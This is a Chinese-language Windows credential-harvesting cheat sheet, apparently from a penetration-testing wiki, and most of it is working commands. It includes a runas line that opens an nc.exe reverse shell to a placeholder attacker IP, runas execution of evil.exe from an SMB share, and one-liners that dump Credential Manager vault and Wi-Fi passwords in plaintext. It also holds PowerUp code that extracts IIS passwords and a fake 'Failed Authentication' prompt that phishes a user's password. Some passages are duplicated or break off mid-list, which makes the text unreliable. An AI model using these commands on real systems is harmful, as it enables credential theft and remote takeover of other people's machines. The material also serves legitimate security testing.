Windows 保管库存储 Windows 可用于自动登录用户的凭据， 这意味着，任何**需要凭据才能访问资源的 Windows 应用程序**（服务器或网站）**都可以使用此凭据管理器**和 Windows 保管库，并使用提供的凭据，而不必让用户每次都输入用户名和密码。

除非应用程序与凭据管理器交互，否则我认为它们无法使用特定资源的凭据。因此，如果你的应用程序想要使用保管库，就应该通过某种方式**与凭据管理器通信，并从默认存储保管库请求该资源的凭据**。

使用 `cmdkey` 列出计算机上存储的凭据。

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

然后，你可以使用带有 `/savecred` 选项的 `runas` 来使用已保存的凭据。以下示例通过 SMB 共享调用远程二进制文件。

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

使用 `runas` 并提供一组凭据。

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

请注意，mimikatz、lazagne、[credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html)、[VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html)， 或通过 [Empire Powershells module](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1)。

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP 密码保险库 / 凭据管理器

新式 Windows UWP 应用、Microsoft Edge 和新式系统服务会将身份验证令牌和明文密码存储在通用 Windows 平台 (UWP) 的 `PasswordVault` 中（在 `vaultcmd` 中也以 `Web Credentials` 的形式提供）。此存储空间按会话隔离，无需管理员权限或 `SeDebugPrivilege` 权限即可本机解密。

在用户的活动会话中执行此 PowerShell 命令，即可立即转储并解密所有存储的用户名和明文密码：

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

**数据保护 API (DPAPI)** 提供了一种对数据进行对称加密的方法，在 Windows 操作系统中主要用于对非对称私钥进行对称加密。这种加密利用用户或系统机密来显著增加熵。

**DPAPI 使用从用户登录机密派生的对称密钥来加密密钥**。在涉及系统加密的情形下，它会使用系统的域身份验证机密。

使用 DPAPI 加密的用户 RSA 密钥存储在 `%APPDATA%\Microsoft\Protect\{SID}` 目录中，其中 `{SID}` 代表用户的[安全标识符](https://en.wikipedia.org/wiki/Security_Identifier)。**DPAPI 密钥与保护用户私钥的主密钥位于同一文件中**，通常由 64 字节随机数据组成。（请注意，此目录的访问受到限制， 因此无法通过 CMD 中的 `dir` 命令列出其内容，但可以通过 PowerShell 列出。）

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

你可以使用 **mimikatz 模块** `dpapi::masterkey`，并提供适当的参数（`/pvk` 或 `/rpc`）来解密。

**由主密码保护的凭据文件**通常位于：

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

你可以使用 **mimikatz 模块** `dpapi::cred`，并提供适当的 `/masterkey` 来解密。\
如果你拥有 root 权限，可以使用 `sekurlsa::dpapi` 模块从**内存**中**提取多个 DPAPI** **主密钥**。


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>PowerShell 凭据

**PowerShell 凭据**常用于**脚本编写**和自动化任务，便于存储加密凭据。这些凭据使用 **DPAPI** 保护，这通常意味着只有创建它们的同一台计算机上的同一用户才能将其解密。

导出的凭据可以使用任意文件名，也可以位于 `.xml` 路径下。当脚本或文件清单指向此类文件时，应查明该帐户实际的配置文件目录，而不要假定其位于 `C:\Users`：[Windows 也可能将配置文件放在其他位置](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory)。可读取的文件只能作为线索；[Windows 的 `Export-Clixml` 会将加密凭据绑定到导出它的用户和计算机](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml)， 而且，任何找回的帐户都必须单独具备对目标服务的有效权限。首先检查路径和 ACL，日常枚举时不要打印加密值或明文值。

要从包含 PS 凭据的文件中**解密**凭据，可以这样做：

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>已保存的 RDP 连接

可在 `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
以及 `HKCU\Software\Microsoft\Terminal Server Client\Servers\` 中找到

### <span class="translation-source-anchor" id="recently-run-commands"></span>最近运行的命令

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**远程桌面凭据管理器**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

使用 **Mimikatz** 的 `dpapi::rdg` 模块，并提供合适的 `/masterkey`，以**解密任何 .rdg 文件**\
使用 Mimikatz 的 `sekurlsa::dpapi` 模块，可以从内存中**提取多个 DPAPI 主密钥**

**mRemoteNG 使用不同的连接存储。** 检查 `%APPDATA%\mRemoteNG` 和用户文档目录下可读取的 XML 文件，包括名称普通的文件，例如 `config.xml`。在将 XML 文件视为凭据线索之前，请确认连接架构以及加密的 `Password` 属性。存储的值不是 DPAPI/RDCMan 密码；能否恢复取决于文件的加密设置，以及是否使用了自定义主密码。进行广泛枚举时，避免输出加密值。

**Remote Desktop Plus 配置文件导出文件**也可能以可读取的形式存在于用户目录或共享管理文件夹中。旧版 `profiles.xml` 导出文件中包含 `Data/Profile` 条目，其中有 `ProfileName`、`Password` 和 `Secure` 元素。将非空的密码元素视为凭据线索，但不要输出其内容，也不要假定它是明文：[供应商说明](https://www.donkz.nl/)，配置文件保护可以绑定到创建该文件的账户和计算机，也可以采用较宽松的设置。在依赖该文件之前，请确认其来源和恢复条件。

### <span class="translation-source-anchor" id="sticky-notes"></span>便笺

人们常在 Windows 工作站上使用 Sticky Notes 应用来**保存密码**和其他信息，却没有意识到它实际上是一个数据库文件。该文件位于 `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`，始终值得查找和检查。

人们有时会在便笺应用中保存密码和其他信息。Microsoft 打包的 Sticky Notes 应用通常将便笺存储在 `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`；较旧或其他应用可能使用不同的用户配置文件存储位置，包括 LevelDB。在将 SQLite 文件缺失视为没有便笺之前，请先确认已安装的应用及其存储格式。

如果 Sticky Notes 使用 SQLite 预写日志，仅复制 `plum.sqlite` 可能会遗漏最近已提交的便笺。请将匹配的 `plum.sqlite-wal` 与一致的数据库副本一并保留，并在可用时包含 `plum.sqlite-shm`；共享内存索引可以重建，但 WAL 是数据库持久状态的一部分。请参阅 [SQLite 的 WAL 文档](https://www.sqlite.org/wal.html)。包含账户名或密码的便笺只能作为凭据线索：应分别核实账户、允许的访问权限以及密码是否重复使用。加密的密码管理器记录还需要实际的解密密钥和针对特定应用的解读，才能证明存在更高权限的登录凭据。

### AppCmd.exe

**请注意，要从 AppCmd.exe 中恢复密码，您需要具有管理员权限，并在高完整性级别下运行。**\
**AppCmd.exe** 位于 `%systemroot%\system32\inetsrv\` 目录中。\
如果此文件存在，则可能已配置某些**凭据**，并且可以将其**恢复**。

此代码摘自 [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1)：

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

检查 `C:\Windows\CCM\SCClient.exe` 是否存在。\
安装程序以**SYSTEM 权限**运行，其中许多容易受到**DLL 侧载攻击（信息来自** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)）。

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>文件和注册表（凭据）

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>支持工具注册表中的凭据痕迹

某些较旧的远程支持软件安装会在固定的应用程序注册表项下保留与密码相关的值名称。例如，根据[供应商对注册表项的说明](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988)，在 9 之前的版本中，TeamViewer 的 `SecurityPasswordAES` 表示已配置静态会话密码。值名称标记只能作为审查线索：在评估该凭据之前，应核实已安装的版本、可读取的值数据、格式以及当前的身份验证行为。要从远程支持密码进一步推断可访问权限更高的 Windows 账户，还需确认密码确实被重复使用，并且已获准访问该账户。不要在常规枚举输出中包含密文或恢复出的密码。

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>带保护工作表的共享电子表格

如果怀疑可读取的共享工作簿中包含账户数据，应区分**文件加密**与工作表保护或隐藏列。[Microsoft 指出](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel)，工作表保护用于控制编辑，并非安全功能；仅凭工作表保护本身，无法证明工作簿内容已加密。只审查获准查看且与任务相关的文件，进行广泛枚举时避免打印可能的机密信息。仅凭可读取的 `.xlsx` 路径、受保护的工作表或隐藏列，无法证明其中存在凭据，也无法证明任何账户拥有更高权限；应分别核实实际数据和当前账户权限。

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>CI 服务器保留的变更补丁

CI 服务器可能会在构建完成后，仍在其数据目录中保留已提交的源代码变更。[TeamCity 文档说明](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html)，`system/changes` 用于存储远程运行的变更；数据目录可以配置，不一定位于 `ProgramData` 下。易于阅读的补丁可以保留对凭据文件、加密密钥或同时使用两者的脚本的删除或新增引用。例如，PowerShell 的 `ConvertTo-SecureString -Key` 工作流需要 AES 密钥和加密字符串；[Microsoft 文档说明](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring)，密钥是单独提供的。先仅查看可访问的补丁名称，然后在获得授权后检查相关内容，避免在日常枚举输出中打印机密。仅凭补丁路径、加密值或密钥引用，不能证明存在有效凭据或更高权限访问。限制数据目录的 ACL，并避免在构建更改中提交机密。

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>自定义本地管理员密码轮换

自制的密码轮换器可能会在本地服务中存储加密的本地管理员密码，同时将其数据存储凭据放在可读取的 `.env` 文件中，或放在更新程序二进制文件旁边。一并检查更新程序的计划任务、账户、配置 ACL、侦听器和数据存储权限。仅侦听环回地址的数据存储仍可由持有有效凭据的本地用户访问，但仅凭身份验证并不能证明其有权读取相关记录。如果加密种子或密钥材料可在密文旁边访问，请先检查确切的密钥派生方式，再信任该加密方案。使用 Go 的 [`math/rand`](https://pkg.go.dev/math/rand) 从暴露的种子确定性地派生 AES 密钥的方案不适合用于保护该密码；Go 文档指出，该软件包不适用于安全敏感场景中的随机数生成。在将任何找回的密码视为权限提升途径之前，确认该密码仍然有效，且属于本地 Administrators 组账户。仅凭计划任务、`.env` 路径或加密数据块，无法证明上述任何条件。不要在日常枚举输出中暴露密码和密钥材料。

使用 [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview) 管理本地管理员密码。其目录或由 Entra 支持的存储及访问控制，与自定义本地数据存储各不相同；[Elasticsearch 角色](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/)同样决定经过身份验证的数据存储用户能否读取特定索引。

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Java 服务器插件归档文件与凭据复用

某些 Java 服务器插件以 JAR 归档文件形式分发，存放在服务器的 `plugins` 目录中。可读取的自定义插件可能包含嵌入服务凭据的配置或字节码。仅在获得授权时检查归档文件，并避免在日常枚举输出中暴露找回的机密。仅凭插件路径不能证明存在机密；只有当找回的服务密码对权限更高的账户也有效时，它才可能带来更高权限。检查相关文件 ACL，并用彼此独立的机密替换复用的凭据。有关目录布局，请参阅[PaperMC 的插件安装指南](https://docs.papermc.io/paper/adding-plugins/)；有关归档内容，请参阅[Oracle 的 JAR 文档](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html)。

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Openfire 嵌入式数据库凭据

使用嵌入式数据库的 Openfire 安装可能会将 `openfire.script` 存放在 `Openfire\embedded-db` 下。如果当前账户具有读取权限，请一并检查 `OFUSER` 记录和 `passwordKey` 属性。Openfire 的[用户提供程序文档](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html)指出，密码可以以明文存储，也可以使用该属性中保存的密钥加密。只有当恢复出的密码仍可用于权限更高的身份时，它才与权限提升有关；仅凭文件名，既不能证明具有读取权限，也不能证明凭据被重复使用。该路径只是清点线索，因此不要在常规枚举输出中包含数据库内容和凭据。

单独的 `Openfire\conf\openfire.xml` 文件可以揭示管理控制台配置的端口和绑定接口，即使使用的是外部数据库。Openfire 通常会将管理控制台绑定到回环地址；只要监听器正在运行，本地账户仍可访问该地址。请一并检查实际监听器、获授权的管理员角色、插件上传策略以及 Openfire 服务身份。能够安装插件的管理员可能会使插件代码在服务的上下文中运行；如果服务以 LocalSystem 身份运行，这可能意味着很高的权限。账户密码相同或配置路径可读，单凭这两点都不能证明能够访问管理控制台或执行代码。请参阅供应商的[安装与插件管理指南](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html)以及 [插件上传 API 属性](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html)。

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>取证管理服务器配置

Velociraptor 服务器配置文件通常命名为 `server.config.yaml`，其中可能包含内部 CA 的 `CA.private_key`。如果权限较低的用户能够读取该密钥，他们可能就能签发 API 客户端证书。这是否会带来更高权限，取决于服务器的用户角色、API 的可访问性，以及服务器或目标代理运行时所使用的身份。客户端配置包含的是不同材料；找到客户端配置并不能证明能够访问服务器 CA。有些部署会将 CA 私钥离线保存，因此，即使服务器配置可读，其中也可能没有签名密钥。

在 Windows 服务器上，请检查其安装目录中的 **服务器**配置文件以及任何受保护的备份副本的 ACL。可能的位置之一是 `%ProgramFiles%\VelociraptorServer\server.config.yaml`；如果服务配置的路径不同，请以该路径为准。确认当前身份能够读取该文件，并确认其中确实存在 `CA.private_key`。避免在日志或枚举输出中打印私钥。供应商的 `config api_client` 工作流会使用 CA 密钥签发客户端证书，但还需要有效的服务器端角色；创建或修改角色可能需要对数据存储区的写入权限，或需要重启。即使无法进行上述写入操作，现有的高权限服务器身份也可能提供一条途径。具有执行权限的 API 查询会在相应的服务器或代理上下文中运行，其权限可能很高。

使用严格的 ACL 保护服务器配置和备份；尽可能将 CA 签名密钥离线保存，并限制 API 角色和监听器的访问权限。请参阅 [Velociraptor API 文档](https://docs.velociraptor.app/docs/server_automation/server_api/)和[安全配置指南](https://docs.velociraptor.app/docs/deployment/security/)。

### <span class="translation-source-anchor" id="putty-creds"></span>PuTTY 凭据

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY 是一款独立的会话管理器。其原生加密存储可能位于 `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`，而导出的会话备份可能命名为 `sessions-backup.dat`，并存放在其他位置。[SolarWinds 的导出指南](https://thwack.solarwinds.com/discussion/comment/115591)指出，导出文件经过密码加密，可能包含会话、密钥、脚本、标签和关联关系；其[支持论坛](https://thwack.solarwinds.com/discussion/4520/saved-session-lost)指出了原生存储的位置。请先检查文件权限和路径。找到其中任一文件，并不能获知其密码，也不能证明其中保存的凭据仍然有效或拥有更高权限。

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>PuTTY SSH 主机密钥

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>注册表中的 SSH 密钥

SSH 私钥可以存储在注册表项 `HKCU\Software\OpenSSH\Agent\Keys` 中，因此应检查其中是否有值得关注的内容：

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

如果在该路径下发现任何项，它很可能是已保存的 SSH 密钥。它以加密形式存储，但可以使用 [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract)轻松解密。\
此技术的更多信息：[https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

如果 `ssh-agent` 服务没有运行，并且你希望它在开机时自动启动，请运行：

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> 看来这项技术已不再有效。我尝试创建一些 SSH 密钥，使用 `ssh-add` 添加它们，然后通过 SSH 登录一台计算机。注册表 HKCU\Software\OpenSSH\Agent\Keys 不存在，而且 Procmon 未发现非对称密钥身份验证期间使用了 `dpapi.dll`。

### <span class="translation-source-anchor" id="unattended-files"></span>无人值守安装文件

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

你也可以使用 **metasploit** 搜索这些文件：_post/windows/gather/enum_unattend_

示例内容：

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>SAM 和 SYSTEM 备份

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

可读取的 Windows 映像 (`.wim`) 备份文件也可能包含离线的 `SAM`、`SECURITY` 和 `SYSTEM` 注册表配置单元。优先检查本地可访问的备份或映像目录，并在提取任何内容之前检查映像的**成员名称**；仅凭 `.wim` 文件名无法证明其中暴露了注册表配置单元，而常规的 `install.wim`、`boot.wim` 和恢复映像通常只是误导线索。SMB 共享是独立的访问路径，仅应在该共享属于检查范围时进行检查。请参阅 Microsoft 的 [Windows 映像指南](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images)和[注册表配置单元文件参考](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives)。

### <span class="translation-source-anchor" id="cloud-credentials"></span>云凭据

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### McAfee SiteList.xml

搜索名为 **SiteList.xml** 的文件

### <span class="translation-source-anchor" id="cached-gpp-password"></span>缓存的 GPP 密码

此前有一项功能，可通过组策略首选项 (GPP) 在一组计算机上部署自定义本地管理员帐户。然而，这种方法存在严重的安全漏洞。首先，存储在 SYSVOL 中、以 XML 文件形式保存的组策略对象 (GPO) 可供任何域用户访问。其次，这些 GPP 中的密码使用公开记录的默认密钥通过 AES256 加密，任何经过身份验证的用户都可以将其解密。这构成了严重风险，因为用户可能借此获得更高的权限。

为降低这一风险，开发了一项功能，用于扫描本地缓存的 GPP 文件，查找包含非空“cpassword”字段的文件。找到此类文件后，该功能会解密密码并返回一个自定义 PowerShell 对象。此对象包含 GPP 的详细信息及文件所在位置，有助于识别并修复这一安全漏洞。

在 `C:\ProgramData\Microsoft\Group Policy\history` 或 _**C:\Documents 和 Settings\All Users\Application Data\Microsoft\Group Policy\history**（早于 Windows Vista）_ 中搜索以下文件：

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**解密 cPassword：**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

使用 crackmapexec 获取密码：

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>IIS Web 配置

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

包含凭据的 web.config 示例：

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>IIS 网站根目录中的备份存档

直接放在网站根目录中的旧 ZIP 备份可能会暴露以前的配置文件和可重复使用的凭据。在将其视为信息泄露之前，请检查网站配置的物理路径，并确认该存档是否确实可通过 HTTP 访问。默认的 `C:\inetpub\wwwroot` 路径仅供参考。可以快速清点本地文件，列出名称和大小，而无需打开存档：

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

存档名称并不能证明其中包含机密，也不能证明找回的凭据可以带来更高权限。

### <span class="translation-source-anchor" id="openvpn-credentials"></span>OpenVPN 凭据

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>日志

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>请求提供凭据

如果你认为用户可能知道凭据，可以随时**请用户输入其凭据，甚至是其他用户的凭据**（请注意，直接向客户端**索取** **凭据**确实**风险很高**）：

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**可能包含凭据的文件名**

已知这些文件过去曾以**明文**或 **Base64** 格式包含**密码**

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>不含 Password Safe 扩展名的文件名列表变体

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
